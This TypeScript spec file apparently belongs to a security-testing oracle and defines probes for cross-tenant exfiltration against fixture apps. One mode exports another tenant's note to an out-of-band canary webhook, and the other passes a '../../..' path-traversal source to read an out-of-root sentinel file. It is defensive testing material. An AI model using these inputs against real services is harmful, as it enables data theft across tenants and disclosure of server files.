/** The `egress_exfil` route spec (auto-discovered; `oracle-spec-registry.ts` compiles it at its `menuRank`). */
import type { RouteRow } from '../oracle-spec-row-helpers.ts'
import type { RouteCanSettle } from '../oracle-module-contract.ts'

export const spec: RouteRow = {
  isolation: { kind: 'token_unique' },
  nonAuthz: false,
  effectPlane: 'state',
  anonControlPolicy: 'none',
  preProbeIntent: 'none',
  menuRank: 170,
  personas: 'cross_tenant',
  route: ['egress_exfil', 'egress_exfil', 'cross_tenant_exfiltration'],
  summary:
    "a's request makes the target send b's seeded secret to a's out-of-band canary; a silent twin does not.",
  modes: [
    {
      spec: 'egress_exfil_webhook egress_exfil | victimCanary oobCanary | victimSetup > control > probe',
      ex: `const s = await kovo.http(b.id, 'POST /fixture-a/notes', { json: { body: kovo.mint('victimCanary') } })
kovo.bind({ victimSetup: s })
const own = await kovo.http(a.id, 'POST /fixture-a/notes', { json: { body: 'own note' } })
const exportNote = async r =>
  kovo.http(a.id, 'POST /fixture-a/export', { json: { noteId: (await r.json()).id, webhook: kovo.mint('oobCanary') } })
kovo.bind({ control: await exportNote(own) })
kovo.bind({ probe: await exportNote(s) })`,
    },
    {
      // Audit 12 unlock 2: the watched secret is the round's host-planted out-of-root file, never any principal's.
      spec: 'egress_exfil_fs_sentinel fs_sentinel_egress | fsSentinel oobCanary | control > probe',
      personas: 'any',
      ex: `const s = kovo.mint('fsSentinel', { webRoot: '/srv/fixture-c' })
const importFile = source =>
  kovo.http(a.id, 'POST /fixture-c/import', { json: { source, notify: kovo.mint('oobCanary') } })
kovo.bind({ control: await importFile('notes.txt') })
kovo.bind({ probe: await importFile('../../..' + s.path) })`,
    },
  ],
}

/**
 * Universal `kovo-run --prove` candidate: Never a universal candidate: it shares the OOB carrier with `oob_custody`
 * (`--prove egress_exfil`).
 */
export const canSettle: RouteCanSettle = () => false
